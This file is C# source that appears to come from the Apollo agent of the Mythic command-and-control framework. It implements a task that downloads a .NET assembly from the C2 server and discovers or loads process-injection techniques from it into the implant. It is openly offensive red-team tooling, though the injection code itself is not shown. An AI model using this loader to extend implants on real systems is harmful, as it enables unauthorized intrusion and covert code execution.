#define COMMAND_NAME_UPPER

#if DEBUG
#define LOAD_INJECTION_TECHNIQUE
#endif

#if LOAD_INJECTION_TECHNIQUE

using ApolloInterop.Classes;
using ApolloInterop.Classes.Core;
using ApolloInterop.Interfaces;
using ApolloInterop.Structs.MythicStructs;
using System.Runtime.Serialization;

namespace Tasks
{
    public class load_injection_technique : Tasking
    {
        [DataContract]
        internal struct LoadInjectionTechniqueParameters
        {
            [DataMember(Name = "file_name")]
            public string FileName;
            [DataMember(Name = "file_id")]
            public string FileId;
            [DataMember(Name = "isolated")]
            public bool? Isolated;
            [DataMember(Name = "discover_only")]
            public bool? DiscoverOnly;
            [DataMember(Name = "load_all")]
            public bool? LoadAll;
            [DataMember(Name = "per_technique_domain")]
            public bool? PerTechniqueDomain;
            [DataMember(Name = "techniques")]
            public string[] Techniques;
        }

        [DataContract]
        internal sealed class LoadInjectionTechniqueResult
        {
            [DataMember(Name = "mode")]
            public string Mode { get; set; } = string.Empty;

            [DataMember(Name = "file_name")]
            public string FileName { get; set; } = string.Empty;

            [DataMember(Name = "file_id")]
            public string FileId { get; set; } = string.Empty;

            [DataMember(Name = "isolated")]
            public bool Isolated { get; set; }

            [DataMember(Name = "load_all")]
            public bool LoadAll { get; set; }

            [DataMember(Name = "per_technique_domain")]
            public bool PerTechniqueDomain { get; set; }

            [DataMember(Name = "candidates")]
            public InjectionTechniqueCandidate[] Candidates { get; set; } = new InjectionTechniqueCandidate[0];

            [DataMember(Name = "loaded")]
            public InjectionTechniqueInfo[] Loaded { get; set; } = new InjectionTechniqueInfo[0];
        }

        public load_injection_technique(IAgent agent, MythicTask data) : base(agent, data)
        {
        }

        public override void Start()
        {
            MythicTaskResponse resp;
            try
            {
                resp = LoadExternalInjectionTechnique();
            }
            catch (System.Exception ex)
            {
                resp = CreateTaskResponse($"Invalid load_injection_technique parameters: {ex.Message}", true, "error");
            }

            _agent.GetTaskManager().AddTaskResponseToQueue(resp);
        }

        private MythicTaskResponse LoadExternalInjectionTechnique()
        {
            LoadInjectionTechniqueParameters parameters = _jsonSerializer.Deserialize<LoadInjectionTechniqueParameters>(_data.Parameters);
            if (!GetAssemblyBytes(parameters, out byte[] assemblyBytes))
            {
                return CreateTaskResponse($"Failed to fetch {parameters.FileName} from Mythic", true, "error");
            }

            bool isolated = parameters.Isolated ?? true;
            bool loadAll = parameters.LoadAll ?? false;
            bool perTechniqueDomain = parameters.PerTechniqueDomain ?? false;
            string[] selectedTechniques = parameters.Techniques ?? new string[0];
            bool discoverOnly = parameters.DiscoverOnly ?? selectedTechniques.Length == 0;
            if (loadAll || selectedTechniques.Length > 0)
            {
                discoverOnly = false;
            }

            if (discoverOnly)
            {
                InjectionTechniqueCandidate[] candidates = _agent.GetInjectionManager().DiscoverTechniques(assemblyBytes, string.Empty);
                if (candidates.Length == 0)
                {
                    return CreateTaskResponse($"No injection techniques found in {parameters.FileName}.", true, "error");
                }

                return CreateTaskResponse(
                    _jsonSerializer.Serialize(new LoadInjectionTechniqueResult
                    {
                        Mode = "discover",
                        FileName = parameters.FileName,
                        FileId = parameters.FileId,
                        Isolated = isolated,
                        LoadAll = false,
                        PerTechniqueDomain = perTechniqueDomain,
                        Candidates = candidates
                    }),
                    true);
            }

            InjectionTechniqueInfo[] loaded = _agent.GetInjectionManager().LoadTechnique(
                assemblyBytes,
                loadAll ? new string[0] : selectedTechniques,
                isolated,
                parameters.FileName,
                perTechniqueDomain);

            if (loaded.Length == 0)
            {
                return CreateTaskResponse($"Failed to load selected injection techniques from {parameters.FileName}.", true, "error");
            }

            return CreateTaskResponse(
                _jsonSerializer.Serialize(new LoadInjectionTechniqueResult
                {
                    Mode = "load",
                    FileName = parameters.FileName,
                    FileId = parameters.FileId,
                    Isolated = isolated,
                    LoadAll = loadAll,
                    PerTechniqueDomain = perTechniqueDomain,
                    Loaded = loaded
                }),
                true);
        }

        private bool GetAssemblyBytes(LoadInjectionTechniqueParameters parameters, out byte[] assemblyBytes)
        {
            if (string.IsNullOrEmpty(parameters.FileName) || string.IsNullOrEmpty(parameters.FileId))
            {
                assemblyBytes = new byte[0];
                return false;
            }

            if (_agent.GetFileManager().GetFileFromStore(parameters.FileName, out assemblyBytes))
            {
                return true;
            }

            if (!_agent.GetFileManager().GetFile(_cancellationToken.Token, _data.ID, parameters.FileId, out assemblyBytes))
            {
                return false;
            }

            _agent.GetFileManager().AddFileToStore(parameters.FileName, assemblyBytes);
            return true;
        }
    }
}

#endif
